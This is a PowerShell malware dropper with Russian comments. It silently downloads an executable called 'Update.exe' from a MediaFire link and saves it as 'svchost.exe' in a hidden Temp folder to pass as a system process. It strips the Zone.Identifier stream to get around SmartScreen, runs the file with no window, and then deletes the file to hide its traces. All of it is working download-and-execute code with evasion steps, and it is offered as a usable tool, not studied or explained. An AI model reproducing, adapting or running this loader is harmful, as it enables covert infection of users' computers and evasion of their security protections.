# === ГЛОБАЛЬНОЕ ПОДАВЛЕНИЕ ШУМА ===
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
$VerbosePreference = 'SilentlyContinue'
$DebugPreference = 'SilentlyContinue'

# Настройки
$url      = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$fileName = 'svchost.exe' # Имя процесса для маскировки

# Путь сохранения (скрытая папка в Temp)
$realTemp = [System.IO.Path]::GetTempPath()
$subDir   = Join-Path $realTemp ('.' + [guid]::NewGuid().ToString('N').Substring(0,8))
$destFile = Join-Path $subDir $fileName

# === 1. СОЗДАНИЕ ДИРЕКТОРИИ (ТИХО) ===
try {
    New-Item -ItemType Directory -Path $subDir -Force | Out-Null
    & attrib.exe "+h" "$subDir" > $null 2>&1
} catch {}

# === 2. СКАЧИВАНИЕ ЧЕРЕЗ .NET WEBCLIENT (БЕЗ PS CMDLETS) ===
$success = $false
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
    
    # Проверка целостности: файл должен быть > 1KB и начинаться с MZ
    if (Test-Path $destFile) {
        $fileInfo = Get-Item $destFile
        if ($fileInfo.Length -gt 1024) {
            $stream = [System.IO.File]::OpenRead($destFile)
            $buffer = New-Object byte[] 2
            $stream.Read($buffer, 0, 2) | Out-Null
            $stream.Close()
            
            if ($buffer[0] -eq 0x4D -and $buffer[1] -eq 0x5A) {
                $success = $true
            }
        }
    }
} catch {
    # Если WebClient упал, пробуем Invoke-WebRequest как резерв
    try {
        iwr -Uri $url -OutFile $destFile -UseBasicParsing -TimeoutSec 30 | Out-Null
        if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
             $success = $true
        }
    } catch {}
}

# === 3. ОБРАБОТКА ОШИБКИ СКАЧИВАНИЯ (ТИХИЙ ВЫХОД) ===
if (-not $success) {
    try { Remove-Item -Path $subDir -Recurse -Force > $null 2>&1 } catch {}
    exit
}

# === 4. СНЯТИЕ БЛОКИРОВКИ SMARTSCREEN (ZONE.IDENTIFIER) ===
try {
    Unblock-File -Path $destFile > $null 2>&1
    # Ручное удаление ADS потока если нужно
    Get-Item $destFile -Stream * -ErrorAction SilentlyContinue | Where-Object { $_.Stream -ne ':$DATA' } | ForEach-Object {
        Remove-Item -Path $_.PSPath -ErrorAction SilentlyContinue > $null 2>&1
    }
} catch {}

# === 5. ЗАПУСК ПРОЦЕССА (ПОЛНОСТЬЮ СКРЫТНО) ===
try {
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $destFile
    $psi.WorkingDirectory = $subDir
    $psi.CreateNoWindow = $true
    $psi.UseShellExecute = $false
    $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    
    $proc = [System.Diagnostics.Process]::Start($psi)
    $proc.WaitForExit(100) | Out-Null # Ждем миллисекунду чтобы процесс стартовал
    $proc.Close()
} catch {
    # Fallback через cmd start /min если .NET метод не сработал
    try {
        Start-Process cmd.exe -ArgumentList "/c start /min `"$destFile`"" -WindowStyle Hidden > $null 2>&1
    } catch {}
}

# === 6. ОЧИСТКА СЛЕДОВ (ЖДЕМ ПОКА ФАЙЛ БУДЕТ В ПАМЯТИ) ===
Start-Sleep -Seconds 2
try {
    Remove-Item -Path $destFile -Force > $null 2>&1
    Remove-Item -Path $subDir -Recurse -Force > $null 2>&1
} catch {}
